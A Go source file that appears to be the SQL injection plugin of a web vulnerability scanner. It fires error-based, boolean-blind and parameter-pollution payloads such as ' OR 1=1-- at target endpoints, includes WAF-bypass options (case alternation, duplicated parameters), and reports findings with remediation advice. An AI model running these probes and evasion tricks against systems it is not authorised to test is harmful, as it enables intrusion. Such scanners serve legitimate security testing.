package sqliengine

import (
	"DORM/bypassers"
	"DORM/models"
	"DORM/sitemapper"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
)

// ============================================================
//  SQL INJECTION ENGINE — v6.0 "Omni-SQLi"
//  Error · UNION · Blind · Time · Header · POST · WAF-Adaptive
// ============================================================

type SQLInjectionPlugin struct{}

func (p *SQLInjectionPlugin) Name() string { return "SQL Injection (Omni-SQLi v5)" }

func (p *SQLInjectionPlugin) Run(rc *models.RunContext, target models.ScanTarget) *models.Vulnerability {
	if !models.IsWebPort(target.Port) {
		return nil
	}

	client := rc.Client()
	baseURL := models.GetURL(target, "")

	// Load WAF info
	wafType := models.GetSharedString(fmt.Sprintf("waf_type_%s", target.IP))

	endpoints := []string{
		"/", "/index.php", "/login.php", "/product.php", "/cart.php",
		"/news.php", "/search.php", "/item.php", "/view.php",
		"/Default.aspx", "/Login.aspx", "/Products.aspx", "/Details.aspx",
		"/login", "/signin", "/search", "/view", "/products", "/items",
	}

	params := []string{
		"id", "cat", "item", "u", "user", "q", "search", "query",
		"p", "pid", "article_id", "news_id", "page", "product_id",
		"order", "sort", "category", "ref",
	}

	// Only the guessed paths the target really serves get the payload grid.
	endpoints = models.LiveEndpoints(rc, client, target, endpoints)

	// Error-based payloads (WAF-adaptive), for the spider phase and Phase 1.
	errorPayloads := GetErrorPayloads(wafType)

	// "Case Alternation" toggle in the WAF Bypass sidebar — doubles the
	// payload set with a case-randomized variant of each (sElEcT, oR).
	// Safe for SQL keywords (case-insensitive in every mainstream dialect),
	// unlike doing this to XSS payloads where "alert" is a case-sensitive
	// JS identifier.
	if rc.ScanPolicy().CaseAlt {
		altPayloads := make([]string, 0, len(errorPayloads))
		for _, p := range errorPayloads {
			altPayloads = append(altPayloads, bypassers.CaseAlternate(p))
		}
		errorPayloads = append(errorPayloads, altPayloads...)
	}

	// ══════════════════════════════════════════════════════════════════════
	// PHASE 0 — Spider Endpoint Integration (GET; the forms and JSON
	// requests follow in post_forms.go)
	// The pages the spider found are real and take these parameters:
	// they go before the guessed grid, which a slow target may not finish.
	// ══════════════════════════════════════════════════════════════════════
	key := "endpoints_" + target.IP
	if existing, ok := models.SharedData.Load(key); ok {
		type job struct{ url, control, param, payload string }
		var jobs []job
		for _, ep := range existing.([]models.Endpoint) {
			if ep.Method != "GET" || len(ep.Params) == 0 {
				continue
			}
			payloads := errorPayloads
			if sitemapper.LeftAlone(target.IP, http.MethodGet, ep.URL) {
				payloads = postPayloads // "OR 1=1" in a link that deletes one row deletes them all
			}
			for _, param := range ep.Params {
				for _, payload := range payloads {
					u, err := url.Parse(ep.URL)
					if err != nil {
						continue
					}
					q := u.Query()
					q.Set(param, payload)
					u.RawQuery = q.Encode()
					c := *u
					q.Set(param, "1")
					c.RawQuery = q.Encode()
					jobs = append(jobs, job{u.String(), c.String(), param, payload})
				}
			}
		}
		if v := rc.First(len(jobs), func(i int) *models.Vulnerability {
			j := jobs[i]
			errMsg, db, ok := errorMatch(client, j.url, j.control)
			if !ok {
				return nil
			}
			return &models.Vulnerability{
				Target:   target,
				Name:     "SQL Injection (Spider-Discovered Endpoint)",
				Severity: "CRITICAL",
				CVSS:     9.8,
				Description: fmt.Sprintf(
					"Database error triggered on spider-discovered endpoint.\nURL: %s\nParam: %s  Payload: %s\nError: %s  DB: %s",
					j.url, j.param, j.payload, errMsg, db,
				),
				Solution:  "Use Prepared Statements.",
				Reference: "OWASP A03:2021 – Injection",
			}
		}); v != nil {
			return v
		}
	}
	if v := RunFormInjection(rc, target); v != nil {
		return v
	}

	// ══════════════════════════════════════════════════════════════════════
	// PHASE 1 — Error-Based SQLi on the guessed paths
	// ══════════════════════════════════════════════════════════════════════
	// One job per request, on the run's workers (rc.First keeps the
	// first finding in loop order, one at a time with a WAF Bypass delay).
	type job struct{ url, control, payload string }
	var jobs []job
	for _, ep := range endpoints {
		for _, param := range params {
			control := fmt.Sprintf("%s%s?%s=1", baseURL, ep, param)
			for _, payload := range errorPayloads {
				jobs = append(jobs, job{fmt.Sprintf("%s%s?%s=%s", baseURL, ep, param, url.QueryEscape(payload)), control, payload})
			}
		}
	}
	if v := rc.First(len(jobs), func(i int) *models.Vulnerability {
		targetURL, payload := jobs[i].url, jobs[i].payload
		errMsg, db, ok := errorMatch(client, targetURL, jobs[i].control)
		if !ok {
			return nil
		}
		return &models.Vulnerability{
			Target:   target,
			Name:     "SQL Injection (Error-Based)",
			Severity: "CRITICAL",
			CVSS:     9.8,
			Description: fmt.Sprintf(
				"Database error triggered (Error-Based SQLi).\nURL: %s\nPayload: %s\nError Match: %s\nDetected DB: %s",
				targetURL, payload, errMsg, db,
			),
			Solution:  "Use Prepared Statements / Parameterized Queries.",
			Reference: "OWASP A03:2021 – Injection",
		}
	}); v != nil {
		return v
	}

	// ══════════════════════════════════════════════════════════════════════
	// PHASE 1b — HTTP Parameter Pollution ("HPP" toggle in the WAF Bypass
	// sidebar). Duplicates the target param with a benign decoy value plus
	// the real payload — WAFs/proxies that only inspect the first (or
	// last) occurrence of a repeated key can miss the value the backend
	// actually resolves.
	// ══════════════════════════════════════════════════════════════════════
	if rc.ScanPolicy().HPP {
		var urls, controls []string
		for _, ep := range endpoints {
			for _, param := range params {
				q := bypassers.PolluteParam(url.Values{}, param, "1", `' OR 1=1--`)
				urls = append(urls, fmt.Sprintf("%s%s?%s", baseURL, ep, q.Encode()))
				controls = append(controls, fmt.Sprintf("%s%s?%s=1", baseURL, ep, param))
			}
		}
		if v := rc.First(len(urls), func(i int) *models.Vulnerability {
			targetURL := urls[i]
			errMsg, db, ok := errorMatch(client, targetURL, controls[i])
			if !ok {
				return nil
			}
			return &models.Vulnerability{
				Target:   target,
				Name:     "SQL Injection (HTTP Parameter Pollution)",
				Severity: "CRITICAL",
				CVSS:     9.8,
				Description: fmt.Sprintf(
					"Database error triggered via a duplicated ('polluted') query parameter — the backend resolved a different occurrence of the parameter than a WAF/proxy inspecting only the first or last one would have.\nURL: %s\nError Match: %s\nDetected DB: %s",
					targetURL, errMsg, db,
				),
				Solution:  "Use Prepared Statements / Parameterized Queries. Reject requests with duplicate parameter names, or explicitly define and enforce single-value handling.",
				Reference: "OWASP A03:2021 – Injection",
			}
		}); v != nil {
			return v
		}
	}

	// ══════════════════════════════════════════════════════════════════════
	// PHASE 2 — UNION-Based Detection
	// ══════════════════════════════════════════════════════════════════════
	unionResult := RunUnionDetection(client, baseURL, target, endpoints, params)
	if unionResult != nil {
		return unionResult
	}

	// ══════════════════════════════════════════════════════════════════════
	// PHASE 4 — Header Injection SQLi
	// ══════════════════════════════════════════════════════════════════════
	headerResult := RunHeaderInjection(rc, client, baseURL, target)
	if headerResult != nil {
		return headerResult
	}

	// ══════════════════════════════════════════════════════════════════════
	// PHASE 5 — Time-Based Blind SQLi
	// ══════════════════════════════════════════════════════════════════════
	timeResult := RunTimeBasedBlind(client, baseURL, target)
	if timeResult != nil {
		return timeResult
	}

	// ══════════════════════════════════════════════════════════════════════
	// PHASE 6 — POST / Auth Bypass
	// ══════════════════════════════════════════════════════════════════════
	postResult := RunPostAuthBypass(rc, client, baseURL, target)
	if postResult != nil {
		return postResult
	}

	// ══════════════════════════════════════════════════════════════════════
	// PHASE 7 — Boolean-Based Blind SQLi (NEW)
	// ══════════════════════════════════════════════════════════════════════
	boolResult := runBooleanBlind(client, baseURL, target, endpoints, params)
	if boolResult != nil {
		return boolResult
	}

	return nil
}

// runBooleanBlind tests for boolean-based blind SQLi by comparing true/false responses.
func runBooleanBlind(client *http.Client, baseURL string, target models.ScanTarget, endpoints, params []string) *models.Vulnerability {
	truePayloads := []string{"' OR '1'='1' --", "' OR 1=1 --", "1 OR 1=1"}
	falsePayloads := []string{"' AND '1'='2' --", "' AND 1=2 --", "1 AND 1=2"}

	for _, ep := range endpoints[:min(len(endpoints), 5)] {
		for _, param := range params[:min(len(params), 5)] {
			// Baseline
			baseURL2 := fmt.Sprintf("%s%s?%s=1", baseURL, ep, param)
			baseResp, err := client.Get(baseURL2)
			if err != nil {
				continue
			}
			baseBody, _ := io.ReadAll(io.LimitReader(baseResp.Body, 65536))
			_ = baseResp.Body.Close()
			baseSize := len(baseBody)

			for i, tp := range truePayloads {
				if i >= len(falsePayloads) {
					break
				}
				fp := falsePayloads[i]

				// True condition
				trueURL := fmt.Sprintf("%s%s?%s=%s", baseURL, ep, param, url.QueryEscape(tp))
				trueResp, err := client.Get(trueURL)
				if err != nil {
					continue
				}
				trueBody, _ := io.ReadAll(io.LimitReader(trueResp.Body, 65536))
				_ = trueResp.Body.Close()
				trueSize := len(trueBody)

				// False condition
				falseURL := fmt.Sprintf("%s%s?%s=%s", baseURL, ep, param, url.QueryEscape(fp))
				falseResp, err := client.Get(falseURL)
				if err != nil {
					continue
				}
				falseBody, _ := io.ReadAll(io.LimitReader(falseResp.Body, 65536))
				_ = falseResp.Body.Close()
				falseSize := len(falseBody)

				// True response should be similar to baseline, false should differ
				trueDiff := abs(trueSize - baseSize)
				falseDiff := abs(falseSize - baseSize)

				if trueDiff < 50 && falseDiff > 200 {
					return &models.Vulnerability{
						Target:   target,
						Name:     "Blind SQL Injection (Boolean-Based)",
						Severity: "CRITICAL",
						CVSS:     9.5,
						Description: fmt.Sprintf(
							"Boolean-based blind SQL injection confirmed.\n"+
								"True condition response matches baseline, false condition diverges significantly.\n\n"+
								"Endpoint: %s\nParameter: %s\n"+
								"True Payload: %s (size: %d, diff from base: %d)\n"+
								"False Payload: %s (size: %d, diff from base: %d)\n"+
								"Baseline size: %d",
							ep, param, tp, trueSize, trueDiff, fp, falseSize, falseDiff, baseSize,
						),
						Solution:  "Use Prepared Statements / Parameterized Queries.",
						Reference: "OWASP Blind SQL Injection",
					}
				}
			}
		}
	}
	return nil
}

func abs(n int) int {
	if n < 0 {
		return -n
	}
	return n
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

// errorMatch fetches u and returns the DB error it shows, if any, and only
// if control (the same request with a harmless value) does not show it too:
// strings such as "SQL syntax" or "Query failed" are ordinary text on a page
// about databases, and a page that always shows one is not an injection.
func errorMatch(client *http.Client, u, control string) (errMsg, db string, ok bool) {
	body, ok := fetchBody(client, u)
	if !ok {
		return "", "", false
	}
	e := firstDBError(body)
	if e == "" {
		return "", "", false
	}
	if cb, ok := fetchBody(client, control); !ok || strings.Contains(cb, e) {
		return "", "", false
	}
	return e, FingerprintDB(body), true
}

// firstDBError returns the first DBErrors entry in body, or "".
func firstDBError(body string) string {
	for _, e := range DBErrors {
		if strings.Contains(body, e) {
			return e
		}
	}
	return ""
}

func fetchBody(client *http.Client, u string) (string, bool) {
	resp, err := client.Get(u)
	if err != nil {
		return "", false
	}
	bodyBytes, _ := io.ReadAll(io.LimitReader(resp.Body, 65536))
	_ = resp.Body.Close()
	return string(bodyBytes), true
}
